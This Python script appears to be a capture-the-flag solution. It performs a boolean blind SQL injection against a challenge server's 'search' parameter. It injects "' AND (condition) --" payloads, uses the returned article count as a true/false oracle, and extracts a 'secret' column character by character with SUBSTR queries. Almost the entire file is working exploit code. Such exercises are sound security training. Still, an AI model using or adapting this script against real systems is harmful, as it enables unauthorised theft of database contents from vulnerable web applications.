import requests
import string
import re

SERVER = 'http://ssof2526.challenges.cwte.me:25262'
TIMEOUT = 60

def test_condition(condition):
    """Test if a SQL condition is TRUE or FALSE"""
    payload = f"' AND ({condition}) --"
    
    try:
        r = requests.get(SERVER, params={'search': payload}, timeout=TIMEOUT)
        
        # Check if we found any articles
        match = re.search(r'Found (\d+) article', r.text)
        if match:
            count = int(match.group(1))
            # If we found articles, condition is TRUE
            return count > 0
        return False

    except Exception as e:
        print(f"    Error: {e}")
        return False

def extract_string(sql_query, max_length=50):
    """Extract a string character by character"""
    result = ""
    charset = string.ascii_letters + string.digits + '_-!@#$%^&*(){}[]<>:;,. '
    
    print(f"[*] Extracting from: {sql_query[:60]}...")
    
    for pos in range(1, max_length + 1):
        found = False
        
        for char in charset:
            char_escaped = char.replace("'", "''")
            condition = f"SUBSTR(({sql_query}), {pos}, 1) = '{char_escaped}'"
            
            if test_condition(condition):
                result += char
                print(f"    Pos {pos}: '{char}' -> {result}")
                found = True
                break
        
        if not found:
            # End of string
            break
    
    return result

print("="*70)
print("  Blind SQL Injection Exploit")
print("="*70)

print("\n[3] Examining tables for flag...")
tables = ["super_s_sof_secrets",]
for table in tables:
  columns = ["secret", ]
  row_count = 1
  for row_idx in range(min(row_count, 5)):
      print(f"\n  --- Row {row_idx + 1} ---")
      for col in columns:
          sql = f"SELECT {col} FROM {table} LIMIT 1 OFFSET {row_idx}"
          value = extract_string(sql, 200)
          print(f"    {col}: {value}")

print("\n" + "="*70)
print("  Extraction Complete!")
print("="*70)